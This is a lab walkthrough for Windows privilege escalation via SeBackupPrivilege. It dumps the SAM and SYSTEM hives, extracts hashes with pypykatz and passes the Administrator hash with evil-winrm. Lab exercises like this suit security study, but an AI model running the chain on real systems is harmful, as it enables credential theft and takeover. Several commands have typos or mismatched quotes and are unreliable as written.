## Exploit
[Windows PrivEsc - SeBackupPrivilege](https://www.youtube.com/watch?v=pWkWIa2dfHY&t=422s)

## Setup
### Windows Setup
* Obtain a Windows 10 ISO and create the target VM for this exploit.
* Open Powershell as administrator and create a new user that will be used for the exploit.
> `net user arwen_svc Vilya123 /add`
* Check to see that the user was created successfully.
> `net user`
* Add the new user to the Remote Management Group.
> `net localgroup "Remote Management Users" arwen_svc /add
* Enable PSRemoting.
> `Enable-PSRemoting -Force`
* Install the module Carbon.
> `Install-Module -Name Carbon`
* Enable script running on the system.
> `Set-ExecutionPolicy RemoteSigned`
* Import the Carbon Module.
> `Import-Module Carbon`
* Grant SeBackupPrivilege to the created user.
> 'Grant-Privilege' -Identity arwen_svc -Privilege SeBackupPrivilege`
* Ensure the created user has SeBackupPrivilege.
> `Test-Privilege' -Identity arwen_svc -Privilege SeBackupPrivilege`
### Kali Setup
* Obtain a Kali VM and create the attacker box for this exploit.
* Install evil-winrm with gem
> `sudo gem install evil-winrm`
* Install pypykatz with pip.
> `pip3 install pypykatz`
## Execution
* On the Kali box, use evil-winrm to get into the Windows 10 box.
> `evil-winrm -i _Windows 10 IP Address_ -u arwen_svc -p "Vilya123"`
* In evil-winrm check that you have SeBackupPrivilege.
> `whoami /priv`
* With this privilege we can read and access any file on the entire Windows 10 system. Make a new directory and cd into it.
> `mkdir C:\temp`
> `cd C:\temp`
* Create a copy of the system and sam registry hive in this folder.
> `reg save hklm\sam C:\sam.hive`

> `reg save hklm\system C:\temp\system.hive`
* download sam.hive and system.hive to the kali box and exit evil-winrm once the downloads have finished.
> `download sam.hive`

> `download system.hive`

> `exit`
 * Use pypykatz to extract the hashes from these .hive files.
> `pypykatz registry --sam sam.hive system.hive`
* copy the Administrator hash and use it to get into the Windows 10 box as Administrator with evil-winrm.
> `evil-windrm -i _Windows 10 IP Address_ -u Administrator -H "_paste Administrator hash here_"`
* If everything worked correctly you should now be in an escalated evil-winrm session on the Windows 10 box without even knowing what the Administrator password actually is.